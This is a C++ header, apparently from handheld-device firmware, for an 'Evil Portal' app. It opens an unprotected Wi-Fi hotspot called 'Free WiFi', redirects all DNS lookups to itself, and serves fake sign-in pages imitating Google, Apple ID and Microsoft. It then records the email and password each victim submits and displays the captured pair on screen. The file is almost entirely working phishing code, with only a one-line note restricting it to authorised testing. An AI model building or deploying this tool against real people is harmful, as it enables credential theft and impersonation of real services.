// =============================================================================
//  EvilPortalApp.h  -  Open SoftAP + captive DNS + fake login page.
//     Selectable templates (Generic / Google / Apple / Microsoft). Captures
//     submitted credentials.  Authorised testing / own networks only.
//     BtnB cycles template, BtnA shows last capture.
// =============================================================================
#pragma once
#include "core/App.h"
#include "ui/UI.h"
#include <WiFi.h>
#include <WebServer.h>
#include <DNSServer.h>

class EvilPortalApp : public App {
public:
    EvilPortalApp() { title = "Evil Portal"; }

    void onEnter() override {
        WiFi.mode(WIFI_AP);
        WiFi.softAP(_ssid, nullptr, 1, 0, 8);
        _dns.start(53, "*", WiFi.softAPIP());
        setupRoutes();
        _http.begin();
        _captures = 0; _clients = 0;
        markDirty();
    }
    void onExit() override {
        _http.close();
        _dns.stop();
        WiFi.softAPdisconnect(true);
        WiFi.mode(WIFI_OFF);
    }

    App* tick(Btn b) override {
        if (b == Btn::Back) return BACK;
        if (b == Btn::Next) { _tpl = (_tpl + 1) % TPL_COUNT; markDirty(); }
        if (b == Btn::Select || b == Btn::Alt) { _showLast = !_showLast; markDirty(); }
        _dns.processNextRequest();
        _http.handleClient();
        uint8_t n = WiFi.softAPgetStationNum();
        if (n != _clients) { _clients = n; markDirty(); }
        return nullptr;
    }

    void draw() override {
        const Palette& p = theme();
        UI::clear();
        UI::header("Evil Portal");
        M5.Display.setFont(&fonts::Font0);
        M5.Display.setTextSize(1);
        M5.Display.setTextDatum(top_left);
        int y = UI::bodyTop() + 2;
        auto row = [&](const char* k, const String& v, uint16_t c) {
            M5.Display.setTextColor(p.textDim, p.bg); M5.Display.drawString(k, 6, y);
            M5.Display.setTextColor(c, p.bg);        M5.Display.drawString(v, 76, y);
            y += 13;
        };
        row("Template", TPL_NAME[_tpl], p.accent == p.bg ? p.text : p.accent);
        row("SSID", _ssid, p.text);
        row("Clients", String(_clients), p.text);
        row("Captured", String(_captures), p.text);
        if (_showLast && _last.length()) {
            M5.Display.setTextColor(p.good, p.bg);
            M5.Display.drawString(_last.substring(0, 36), 6, y);
        }
        UI::footer("Tmpl", "Last", "Back");
    }

private:
    static constexpr int TPL_COUNT = 4;
    static constexpr const char* TPL_NAME[TPL_COUNT] =
        {"Generic", "Google", "Apple", "Microsoft"};

    void setupRoutes() {
        auto portal = [this]() { _http.send(200, "text/html", page()); };
        _http.on("/", portal);
        _http.on("/login", HTTP_POST, [this]() {
            String u = _http.arg("email"); if (!u.length()) u = _http.arg("user");
            String pw = _http.arg("password");
            if (u.length() || pw.length()) { _captures++; _last = u + " / " + pw; markDirty(); }
            _http.sendHeader("Location", "/", true);
            _http.send(302, "text/plain", "");
        });
        _http.onNotFound(portal);
    }

    String page() {
        const char* title; const char* sub; const char* accent;
        switch (_tpl) {
            case 1: title="Google";    sub="Sign in to continue";     accent="#1a73e8"; break;
            case 2: title="Apple ID";  sub="Sign in to your account"; accent="#000000"; break;
            case 3: title="Microsoft"; sub="Sign in";                 accent="#0067b8"; break;
            default:title="WiFi Login";sub="Sign in to access the internet"; accent="#2d9d5c"; break;
        }
        String h;
        h.reserve(900);
        h += F("<!doctype html><html><head><meta name=viewport "
               "content='width=device-width,initial-scale=1'><title>Sign in</title><style>"
               "body{font-family:Segoe UI,Arial;background:#f2f2f2;margin:0}"
               ".c{max-width:360px;margin:52px auto;background:#fff;padding:30px;"
               "border-radius:12px;box-shadow:0 2px 16px rgba(0,0,0,.12)}"
               "h2{margin:0 0 4px}p{color:#666;margin:0 0 18px;font-size:14px}"
               "input{width:100%;padding:12px;margin:8px 0;border:1px solid #ccc;"
               "border-radius:8px;box-sizing:border-box}"
               "button{width:100%;padding:12px;color:#fff;border:0;border-radius:8px;"
               "font-size:15px;margin-top:10px;background:");
        h += accent; h += F("}</style></head><body><div class=c><h2>");
        h += title; h += F("</h2><p>"); h += sub;
        h += F("</p><form action='/login' method='post'>"
               "<input name=email type=text placeholder='Email or phone' required>"
               "<input name=password type=password placeholder='Password' required>"
               "<button type=submit>Sign in</button></form></div></body></html>");
        return h;
    }

    WebServer  _http{80};
    DNSServer  _dns;
    const char* _ssid = "Free WiFi";
    uint32_t   _captures = 0;
    uint8_t    _clients  = 0;
    int        _tpl = 0;
    bool       _showLast = false;
    String     _last;
};
